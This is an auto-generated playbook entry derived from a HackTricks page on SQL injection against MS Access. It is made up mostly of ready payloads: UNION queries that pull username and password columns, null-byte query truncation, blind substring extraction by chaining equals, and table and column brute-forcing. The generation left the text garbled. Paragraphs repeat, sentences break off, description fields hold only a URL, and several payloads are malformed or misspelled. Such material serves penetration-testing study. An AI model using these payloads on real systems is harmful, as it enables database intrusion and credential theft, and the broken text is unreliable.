# MS Access SQL Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4ABF70E1EF469518`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/sql-injection/ms-access-sql-injection.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/ms-access-sql-injection.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

https://www.w3schools.com/sql/trysql.asp?filename=trysql\_func\_ms\_format\&ss=-1

## Concept

https://www.w3schools.com/sql/trysql.asp?filename=trysql\_func\_ms\_format\&ss=-1

## Objective

Reproduce the documented solution for MS Access SQL Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- String Concatenation
- Comments
- Comments (command 2)
- LIMIT

## Tools

sqlmap, file

## Phases

### analysis: String Concatenation

String concatenation is possible with & (%26) and + (%2b) characters.

Documented artifact:
1' UNION SELECT 'web' %2b 'app' FROM table%00
1' UNION SELECT 'web' %26 'app' FROM table%00

### analysis: Comments

There are no comments in MS access, but apparently it's possible to remove the last of a query with a NULL char: If this is not working you could always fix the syntax of the query:

Documented artifact:
1' union select 1,2 from table%00

### analysis: Comments (command 2)

There are no comments in MS access, but apparently it's possible to remove the last of a query with a NULL char: If this is not working you could always fix the syntax of the query:

Documented artifact:
1' UNION SELECT 1,2 FROM table WHERE ''='

### analysis: LIMIT

The LIMIT operator isn't implemented. However, it's possible to limit SELECT query results to the first N table rows using the TOP operator. TOP accepts as argument an integer, representing the number of rows to be returned. Just like TOP you can use LAST which will get the rows from the end.

Documented artifact:
1' UNION SELECT TOP 3 attr FROM table%00

**Expected:** returned.

### analysis: UNION Queries/Sub queries

In a SQLi you usually will want to somehow execute a new query to extract information from other tables. MS Access always requires that in subqueries or extra queries a FROM is indicated.\ So, if you want to execute a UNION SELECT or UNION ALL SELECT or a SELECT between parenthesis in a condition, you always need to indicate a FROM with a valid table name.\ Therefore, you need to know a valid table name.

Documented artifact:
-1' UNION SELECT username,password from users%00

### analysis: Chaining equals + Substring

{% hint style="warning" %} This will allow you to exfiltrate values of the current table without needing to know the name of the table. {% endhint %} MS Access allows weird syntax such as '1'=2='3'='asd'=false. As usually the SQL injection will be inside a WHERE clause we can abuse that. Imagine you have a SQLi in a MS Access database and you know (or guessed) that one column name is username, and thats the field you want to exfiltrate. You could check the different responses of the web app when

Documented artifact:
'=(Mid(username,1,3)='adm')='

### analysis: Chaining equals + Substring (command 2)

{% hint style="warning" %} This will allow you to exfiltrate values of the current table without needing to know the name of the table. {% endhint %} MS Access allows weird syntax such as '1'=2='3'='asd'=false. As usually the SQL injection will be inside a WHERE clause we can abuse that. Imagine you have a SQLi in a MS Access database and you know (or guessed) that one column name is username, and thats the field you want to exfiltrate. You could check the different responses of the web app when

Documented artifact:
'=(Mid((select last(useranme) from (select top 1 username from usernames)),1,3)='Alf')='

### analysis: Brute-forcing Tables names

Using the chaining equals technique you can also bruteforce table names with something like: You can also use a more traditional way: _Feel free to check this in the online playground._ Sqlmap common table names: https://github.com/sqlmapproject/sqlmap/blob/master/data/txt/common-tables.txt There is another list in http://nibblesec.org/files/MSAccessSQLi/MSAccessSQLi.html

Documented artifact:
'=(select+top+1+'lala'+from+)='

### analysis: Brute-forcing Tables names (command 2)

Using the chaining equals technique you can also bruteforce table names with something like: You can also use a more traditional way: _Feel free to check this in the online playground._ Sqlmap common table names: https://github.com/sqlmapproject/sqlmap/blob/master/data/txt/common-tables.txt There is another list in http://nibblesec.org/files/MSAccessSQLi/MSAccessSQLi.html

Documented artifact:
-1' AND (SELECT TOP 1 )%00

### analysis: Brute-Forcing Columns names

You can brute-force current columns names with the chaining equals trick with: Or with a group by: Or you can brute-force column names of a different table with:

Documented artifact:
'=column_name='

### analysis: Brute-Forcing Columns names (command 2)

You can brute-force current columns names with the chaining equals trick with: Or with a group by: Or you can brute-force column names of a different table with:

Documented artifact:
-1' GROUP BY column_name%00

### analysis: Brute-Forcing Columns names (command 3)

You can brute-force current columns names with the chaining equals trick with: Or with a group by: Or you can brute-force column names of a different table with:

Documented artifact:
'=(SELECT TOP 1 column_name FROM valid_table_name)='

-1' AND (SELECT TOP 1 column_name FROM valid_table_name)%00

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/sql-injection/ms-access-sql-injection.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/ms-access-sql-injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
